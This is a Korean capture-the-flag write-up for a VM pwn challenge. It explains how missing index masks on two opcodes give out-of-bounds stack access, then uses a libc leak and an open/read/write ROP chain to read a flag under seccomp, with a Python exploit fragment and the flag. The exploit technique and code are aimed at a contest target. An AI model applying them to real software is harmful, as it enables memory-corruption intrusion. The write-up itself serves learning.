# BYPASS CTF 2026-27 Quals - [Pwn] Cuttlefish

| 분야 | 점수 | 풀이 |
|---|---|---|
| Pwn | 100 | 2026-12-27 10:15 KST |

### Description

> A small virtual machine runs whatever program you feed it. There is no shell to pop here — read the flag out of `/flag.txt` on the server.
>
> `nc <server> 9103`

<br>

### Analysis

바이너리는 stripped PIE에 Full RELRO, canary, NX, 거기에 seccomp까지 걸려있다.

`execve`는 막혀있고 `open`, `read`, `write`, `close`, `exit`만 열려있다.

그래서 쉘이 아니라 `/flag.txt`를 직접 읽어 내보내야한다.

main은 4바이트 길이를 받고 그만큼을 malloc 버퍼로 읽은 뒤 VM executor로 넘긴다.

VM은 레지스터 `r[0..7]`와 메모리 `mem[0..31]`을 스택에 두고 opcode를 돈다.

로드/mov/add/sub/xor, 그리고 `30 a b`(`r[a]=mem[r[b]]`), `31 a b`(`mem[r[a]]=r[b]`), 입출력이 있다.

op20/op21은 인덱스를 `&0x1f`로 자르는데 op30/op31은 레지스터 값을 인덱스로 그대로 쓴다.

마스크가 빠져있다.

![op31 처리부. 인덱스에 마스크가 없다](img/03.png)

스택 기준 임의 읽기/쓰기가 되는것이다.

<br>

### Exploit

슬롯을 재보니 `mem[45]`에 `libc+0x29d90`(main 복귀주소), `mem[39]`에 VM의 리턴주소가 들어있었다.

op30으로 `mem[45]`를 누수해 libc base를 구하고, op31로 `mem[39]`부터 ROP 체인을 덮었다.

`read`로 경로를 받고 `open`, `read`, `write`로 플래그를 내보내는 평범한 체인이다.

로컬에선 바로 되었다.

![로컬에서 체인 검증](img/04.png)

<br>

### 삽질

그런데 원격에선 `ink loaded. running.` 뒤로 아무것도 안나왔다.

base도 가젯도 로컬과 같은데 `open`한 fd에서 `read`가 멈춰버린다.

알고보니 상속된 fd 3, 4가 블로킹 소켓이라 `open`이 돌려주는 fd가 3이 아니었다.

`rax`를 `rdi`로 옮기는 가젯이 없어서, 경로를 읽은뒤 `close(3)`, `close(4)`로 비우고 `open`이 fd 3을 받게 만들었다.

출력용 fd 1은 그대로 두었다.

```python
def wr(idx,val,rel):            # mem[idx] = (base+val) or const. op12 add / op31 store
    b=(LD(2,val)+OP(0x12,2,0)) if rel else LD(2,val)
    return b+LD(1,idx)+OP(0x31,1,2)

prog = LD(1,45)+OP(0x30,0,1)+LD(2,0x29d90)+OP(0x13,0,2)   # r0 = mem[45]-0x29d90 = libc base
chain=[Gg('pop_rdi'),C(0),Gg('pop_rsi'),O(PATH),Gg('pop_rdx_rbx'),C(0x20),C(0),Gg('read'),
       Gg('pop_rdi'),C(3),Gg('close'), Gg('pop_rdi'),C(4),Gg('close'),     # 상속 fd 비우기
       Gg('pop_rdi'),O(PATH),Gg('pop_rsi'),C(0),Gg('open'),                # open -> fd 3
       Gg('pop_rdi'),C(3),Gg('pop_rsi'),O(CONT),Gg('pop_rdx_rbx'),C(0x100),C(0),Gg('read'),
       Gg('pop_rdi'),C(1),Gg('pop_rsi'),O(CONT),Gg('pop_rdx_rbx'),C(0x100),C(0),Gg('write'),
       Gg('cleanexit')]
idx=39
for val,rel in chain: prog+=wr(idx,val,rel); idx+=1
p.send(struct.pack('<I',len(prog))+prog+b'/flag.txt\0')
```

![원격에서 플래그 획득](img/06.png)

flag is

***BYPASS\_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}***
